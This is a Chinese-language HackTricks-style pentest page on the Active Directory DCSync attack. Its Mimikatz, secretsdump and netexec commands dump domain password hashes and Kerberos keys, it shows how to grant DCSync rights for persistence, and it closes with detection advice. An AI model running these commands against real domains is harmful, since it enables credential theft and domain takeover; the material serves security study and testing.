# DCSync

{{#include ../../banners/hacktricks-training.md}}

## DCSync

**DCSync** 权限意味着在域本身上拥有以下权限：**DS-Replication-Get-Changes**、**Replicating Directory Changes All** 和 **Replicating Directory Changes In Filtered Set**。<sup>[[3]](#references)</sup>

**关于 DCSync 的重要说明：**

- **DCSync attack 会模拟 Domain Controller 的行为，并使用 Directory Replication Service Remote Protocol (MS-DRSR) 请求其他 Domain Controller 复制信息**。由于 MS-DRSR 是 Active Directory 的有效且必要功能，因此无法将其关闭或禁用。
- 默认情况下，只有 **Domain Admins、Enterprise Admins、Administrators 和 Domain Controllers** 组拥有所需权限。
- 实际上，**完整的 DCSync** 需要在域命名上下文中拥有 **`DS-Replication-Get-Changes` + `DS-Replication-Get-Changes-All`**。`DS-Replication-Get-Changes-In-Filtered-Set` 通常会与它们一起委派，但单独使用时，它与同步**机密 / RODC 筛选属性**（例如旧版 LAPS 风格的机密）关系更大，而非完整的 krbtgt dump。<sup>[[2]](#references)</sup>
- 如果任何帐户密码以可逆加密方式存储，Mimikatz 中有一个选项可以返回明文密码。

### Enumeration

使用 `powerview` 检查哪些主体拥有这些权限：

```bash
Get-ObjectAcl -DistinguishedName "dc=dollarcorp,dc=moneycorp,dc=local" -ResolveGUIDs | ?{($_.ObjectType -match 'replication-get') -or ($_.ActiveDirectoryRights -match 'GenericAll') -or ($_.ActiveDirectoryRights -match 'WriteDacl')}
```

如果你想重点检查拥有 DCSync 权限的**非默认主体**，请筛除内置的复制权限组，只审查非预期的受托主体：

```powershell
$domainDN = "DC=dollarcorp,DC=moneycorp,DC=local"
$default = "Domain Controllers|Enterprise Domain Controllers|Domain Admins|Enterprise Admins|Administrators"
Get-ObjectAcl -DistinguishedName $domainDN -ResolveGUIDs |
  Where-Object {
    $_.ObjectType -match 'replication-get' -or
    $_.ActiveDirectoryRights -match 'GenericAll|WriteDacl'
  } |
  Where-Object { $_.IdentityReference -notmatch $default } |
  Select-Object IdentityReference,ObjectType,ActiveDirectoryRights
```

### 本地 Exploit

```bash
Invoke-Mimikatz -Command '"lsadump::dcsync /user:dcorp\krbtgt"'
```

### 远程 Exploit

```bash
secretsdump.py -just-dc <user>:<password>@<ipaddress> -outputfile dcsync_hashes
[-just-dc-user <USERNAME>] #To get only of that user
[-ldapfilter '(adminCount=1)'] #Or scope the dump to objects matching an LDAP filter
[-just-dc-ntlm] #Only NTLM material, faster/cleaner when you don't need Kerberos keys
[-pwd-last-set] #To see when each account's password was last changed
[-user-status] #Show if the account is enabled/disabled while dumping
[-history] #To dump password history, may be helpful for offline password cracking
```

实用的范围限定示例：<sup>[[1]](#references)</sup>

```bash
# Only the krbtgt account
secretsdump.py -just-dc-user krbtgt <DOMAIN>/<USER>:<PASSWORD>@<DC_IP>

# Only privileged objects selected through LDAP
secretsdump.py -just-dc-ntlm -ldapfilter '(adminCount=1)' <DOMAIN>/<USER>:<PASSWORD>@<DC_IP>

# Add metadata and password history for cracking/reuse analysis
secretsdump.py -just-dc-ntlm -history -pwd-last-set -user-status <DOMAIN>/<USER>:<PASSWORD>@<DC_IP>
```

### 使用捕获的 DC machine TGT (ccache) 执行 DCSync

审查域控制器上的服务时，请区分其本地服务标识与网络标识。[Microsoft 文档](https://learn.microsoft.com/en-us/sql/database-engine/configure-windows/configure-windows-service-accounts-and-permissions)指出，SQL Server 虚拟帐户 (`NT SERVICE\...`) 访问网络资源时使用的是主机计算机帐户。在域控制器上，这意味着 DC machine account 可能与 replication-rights 审查相关；但仅仅在服务上获得立足点，并不能证明可以导出 machine TGT，也不能证明可用它进行 DCSync 身份验证。在将其视为一条攻击路径之前，请验证实际服务标识、出站身份验证上下文、可用票据或凭据，以及有效的复制权限。

在 unconstrained-delegation 的 export-mode 场景中，你可能捕获到 Domain Controller machine TGT（例如，用于 `krbtgt@DOMAIN` 的 `DC1$@DOMAIN`）。随后，你可以使用该 ccache 以 DC 身份进行身份验证，并在无需密码的情况下执行 DCSync。<sup>[[5]](#references)</sup>

```bash
# Generate a krb5.conf for the realm (helper)
netexec smb <DC_FQDN> --generate-krb5-file krb5.conf
sudo tee /etc/krb5.conf < krb5.conf

# netexec helper using KRB5CCNAME
KRB5CCNAME=DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache \
  netexec smb <DC_FQDN> --use-kcache --ntds

# Or Impacket with Kerberos from ccache
KRB5CCNAME=DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache \
  secretsdump.py -just-dc -k -no-pass <DOMAIN>/ -dc-ip <DC_IP>
```

操作说明：

- **Impacket 的 Kerberos 路径会先访问 SMB**，然后才调用 DRSUAPI。如果环境强制执行 **SPN target name validation**，完整 dump 可能会失败，并提示 `Policy SPN target name validation might be restricting full DRSUAPI dump. Try -just-dc-user`。
- 在这种情况下，可以先为目标 DC 请求 **`cifs/<dc>`** 服务票据，或者对你急需的账户使用 **`-just-dc-user`**。
- 如果你只有较低级别的复制权限，LDAP/DirSync 式同步仍可能暴露 **confidential** 或 **RODC-filtered** 属性（例如旧版 `ms-Mcs-AdmPwd`），而无需完整复制 krbtgt。<sup>[[2]](#references)</sup>

`-just-dc` 会生成 3 个文件：

- 一个包含 **NTLM hashes**
- 一个包含 **Kerberos keys**
- 一个包含来自 NTDS 的明文密码，适用于启用了[**可逆加密**](https://docs.microsoft.com/en-us/windows/security/threat-protection/security-policy-settings/store-passwords-using-reversible-encryption)的账户。你可以通过以下方式查找启用了可逆加密的用户：

  ```bash
  Get-DomainUser -Identity * | ? {$_.useraccountcontrol -like '*ENCRYPTED_TEXT_PWD_ALLOWED*'} |select samaccountname,useraccountcontrol
  ```

### Persistence

如果你是域管理员，可以借助 PowerView 将这些权限授予任何用户：<sup>[[3]](#references)</sup>

```bash
Add-ObjectAcl -TargetDistinguishedName "dc=dollarcorp,dc=moneycorp,dc=local" -PrincipalSamAccountName username -Rights DCSync -Verbose
```

Linux 操作者也可以使用 `bloodyAD` 执行相同操作：

```bash
bloodyAD --host <DC_IP> -d <DOMAIN> -u <USER> -p '<PASSWORD>' add dcsync <TRUSTEE>
```

然后，你可以在以下命令的输出中查找这 3 项权限（你应该能在 "ObjectType" 字段中看到权限名称），以**检查用户是否已正确分配这些权限**：

```bash
Get-ObjectAcl -DistinguishedName "dc=dollarcorp,dc=moneycorp,dc=local" -ResolveGUIDs | ?{$_.IdentityReference -match "student114"}
```

### 缓解措施

- Security Event ID 4662（必须为对象启用 Audit Policy）– 对对象执行了操作<sup>[[4]](#references)</sup>
- Security Event ID 5136（必须为对象启用 Audit Policy）– 修改了目录服务对象
- Security Event ID 4670（必须为对象启用 Audit Policy）– 更改了对象的权限
- AD ACL Scanner - 创建并比较 ACL 报告。[https://github.com/canix1/ADACLScanner](https://github.com/canix1/ADACLScanner)

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [Impacket 更新日志](https://github.com/fortra/impacket/blob/master/ChangeLog.md)
- [2] [DirSync：利用 Replication Get-Changes 和 Get-Changes-In-Filtered-Set](https://simondotsh.com/infosec/2022/07/11/dirsync.html)
- [3] [DCSync：从域控制器转储密码哈希](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/dump-password-hashes-from-domain-controller-with-dcsync)
- [4] [DCSync](https://yojimbosecurity.ninja/dcsync/)
- [5] [HTB：Delegate — SYSVOL 凭据 → Targeted Kerberoast → Unconstrained Delegation → DCSync 获取 DA 权限](https://0xdf.gitlab.io/2025/09/12/htb-delegate.html)

{{#include ../../banners/hacktricks-training.md}}
